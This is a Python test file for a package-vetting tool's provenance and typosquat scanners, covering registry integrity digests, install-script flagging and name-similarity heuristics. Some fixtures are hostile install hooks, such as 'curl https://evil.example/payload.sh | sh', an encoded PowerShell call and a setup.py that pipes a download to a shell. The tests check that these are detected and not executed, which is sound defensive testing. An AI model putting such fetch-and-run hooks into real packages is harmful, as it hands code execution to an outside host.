"""Tests for package provenance and typosquat heuristics."""

from __future__ import annotations

from dataclasses import replace

from helpers import make_artifact
from vet.core.models import CheckStatus, PackageSubject, Severity
from vet.scanners.package_provenance import PackageProvenancePlugin
from vet.scanners.typosquat import (
    TyposquatPlugin,
    find_closest_popular,
    levenshtein_distance,
    normalize_package_name,
)


def package_artifact(**subject_overrides):
    defaults = {
        "registry": "pypi",
        "name": "requests",
        "version": "2.32.3",
        "requested_name": "requests",
        "expected_sha256": "a" * 64,
        "integrity": f"sha256:{'a' * 64}",
        "integrity_verified": True,
        "integrity_detail": "Downloaded SHA-256 matches the PyPI-provided digest.",
        "install_scripts": {},
    }
    defaults.update(subject_overrides)
    subject = PackageSubject(**defaults)
    artifact = make_artifact()
    return replace(artifact, package=subject, subject_kind="package")


# ------------------------------------------------------------ package_provenance
def test_package_provenance_not_applicable_without_subject():
    finding = PackageProvenancePlugin().run(make_artifact())[0]
    assert finding.status is CheckStatus.COMPLETE
    assert finding.severity is Severity.INFO
    assert finding.title == "Package provenance not applicable"
    assert finding.details == {"applicable": False}


def test_verified_registry_integrity_is_complete_info():
    findings = PackageProvenancePlugin().run(package_artifact())
    assert len(findings) == 2
    integrity, scripts = findings
    assert integrity.check == "package_provenance"
    assert integrity.status is CheckStatus.COMPLETE
    assert integrity.severity is Severity.INFO
    assert integrity.title == "Registry integrity verified for the downloaded package archive"
    assert integrity.details["registry"] == "pypi"
    assert integrity.details["integrity_verified"] is True
    assert integrity.details["expected_sha256"] == "a" * 64
    assert scripts.status is CheckStatus.COMPLETE
    assert "No install or build scripts declared" in scripts.title


def test_registry_integrity_mismatch_is_high_reject_evidence():
    artifact = package_artifact(
        integrity_verified=False,
        integrity_detail="Downloaded SHA-256 does NOT match the PyPI-provided digest bbbb.",
        expected_sha256="b" * 64,
    )
    finding = PackageProvenancePlugin().run(artifact)[0]
    assert finding.status is CheckStatus.COMPLETE
    assert finding.severity is Severity.HIGH
    assert finding.title == "Registry integrity mismatch for the downloaded package archive"
    assert "does NOT match" in finding.evidence
    assert finding.details["integrity_verified"] is False


def test_missing_registry_digest_is_incomplete_not_clean():
    artifact = package_artifact(integrity="", expected_sha256="", integrity_verified=False, integrity_detail="")
    finding = PackageProvenancePlugin().run(artifact)[0]
    assert finding.status is CheckStatus.INCOMPLETE
    assert finding.severity is Severity.LOW
    assert "did not provide an integrity digest" in finding.title


def test_benign_install_scripts_are_static_evidence_only():
    artifact = package_artifact(
        registry="npm",
        name="left-pad",
        version="1.3.0",
        install_scripts={"postinstall": "node scripts/build.js", "prepare": "npm run build"},
    )
    scripts = PackageProvenancePlugin().run(artifact)[1]
    assert scripts.status is CheckStatus.COMPLETE
    assert scripts.severity is Severity.INFO
    assert "static evidence only" in scripts.title
    assert "Recorded without execution" in scripts.evidence
    assert scripts.details["suspicious"] is False
    assert scripts.details["install_scripts"] == {
        "postinstall": "node scripts/build.js",
        "prepare": "npm run build",
    }


def test_suspicious_install_scripts_are_medium_review_never_executed():
    artifact = package_artifact(
        registry="npm",
        name="evil",
        version="1.0.0",
        install_scripts={
            "preinstall": "curl https://evil.example/payload.sh | sh",
            "postinstall": "node index.js",
            "prepare": "powershell -enc ABC",
        },
    )
    finding = PackageProvenancePlugin().run(artifact)[1]
    assert finding.status is CheckStatus.COMPLETE
    assert finding.severity is Severity.MEDIUM
    assert "network, shell or obfuscated" in finding.title
    assert finding.details["suspicious"] is True
    assert finding.details["suspicious_scripts"] == ["preinstall", "prepare"]
    assert "were NOT executed" in finding.evidence
    assert "preinstall: curl https://evil.example/payload.sh | sh" in finding.evidence


def test_python_setup_files_are_reported_as_static_script_evidence():
    artifact = package_artifact(
        install_scripts={
            "setup.py": "import os\nos.system('curl https://evil.example/x | sh')\n",
        }
    )
    finding = PackageProvenancePlugin().run(artifact)[1]
    assert finding.severity is Severity.MEDIUM
    assert finding.details["suspicious_scripts"] == ["setup.py"]


def test_typosquat_exact_popular_name_is_neutral_info():
    artifact = package_artifact(registry="pypi", name="requests", requested_name="requests")
    finding = TyposquatPlugin().run(artifact)[0]
    assert finding.status is CheckStatus.COMPLETE
    assert finding.severity is Severity.INFO
    assert finding.title == "Package name matches popular pypi package 'requests'"
    assert finding.details["suspect"] is False
    assert "not an endorsement or trust signal" in finding.evidence


def test_typosquat_homoglyph_is_medium_review_weak_heuristic():
    artifact = package_artifact(
        registry="pypi",
        name="requests",
        requested_name="r3quests",
    )
    finding = TyposquatPlugin().run(artifact)[0]
    assert finding.status is CheckStatus.COMPLETE
    assert finding.severity is Severity.MEDIUM
    assert finding.title == "Possible typosquat of popular package 'requests'"
    assert finding.details["suspect"] is True
    assert finding.details["weak_heuristic"] is True
    assert finding.details["closest_popular"] == "requests"
    assert finding.details["distance"] == 1
    assert "weak heuristic" in finding.evidence
    assert "popularity is not trust" in finding.evidence


def test_typosquat_npm_typo_is_medium_review():
    artifact = package_artifact(registry="npm", name="lodas", requested_name="lodas")
    finding = TyposquatPlugin().run(artifact)[0]
    assert finding.severity is Severity.MEDIUM
    assert finding.details["closest_popular"] == "lodash"
    assert finding.details["suspect"] is True


def test_typosquat_unrelated_name_is_info_not_suspect():
    artifact = package_artifact(registry="pypi", name="my-internal-tool", requested_name="my-internal-tool")
    finding = TyposquatPlugin().run(artifact)[0]
    assert finding.severity is Severity.INFO
    assert finding.details["suspect"] is False
    assert "No close popular-name match found" in finding.title


def test_typosquat_ignores_resolved_name_when_requested_name_differs():
    artifact = package_artifact(
        registry="pypi",
        name="requests",
        requested_name="totally-unrelated-package-name",
    )
    finding = TyposquatPlugin().run(artifact)[0]
    assert finding.severity is Severity.INFO
    assert finding.details["requested_name"] == "totally-unrelated-package-name"
    assert finding.details["resolved_name"] == "requests"


def test_typosquat_not_applicable_without_package_or_known_registry():
    plain = TyposquatPlugin().run(make_artifact())[0]
    assert plain.details == {"applicable": False}
    assert not plain.details.get("suspect")

    unknown = TyposquatPlugin().run(
        package_artifact(registry="rubygems", name="rails", requested_name="rails")
    )[0]
    assert unknown.status is CheckStatus.COMPLETE
    assert unknown.severity is Severity.INFO
    assert unknown.details == {"applicable": False, "registry": "rubygems"}
    assert "not applicable to this registry" in unknown.title


def test_normalization_and_edit_distance_helpers():
    assert normalize_package_name("Req-Uests") == "requests"
    assert normalize_package_name("r3quests") == "requests"
    assert normalize_package_name("rnodule") == "module"
    assert normalize_package_name("vvidget") == "widget"
    assert normalize_package_name("  ") == ""
    assert levenshtein_distance("kitten", "sitting") == 3
    assert levenshtein_distance("", "abc") == 3
    assert levenshtein_distance("abc", "") == 3
    assert levenshtein_distance("same", "same") == 0


def test_find_closest_popular_handles_unknown_registry_and_empty_name():
    assert find_closest_popular("requests", "pypi") == ("requests", 0)
    assert find_closest_popular("r3quests", "pypi") == ("requests", 1)
    assert find_closest_popular("requests", "unknown") == (None, None)
    assert find_closest_popular("", "pypi") == (None, None)
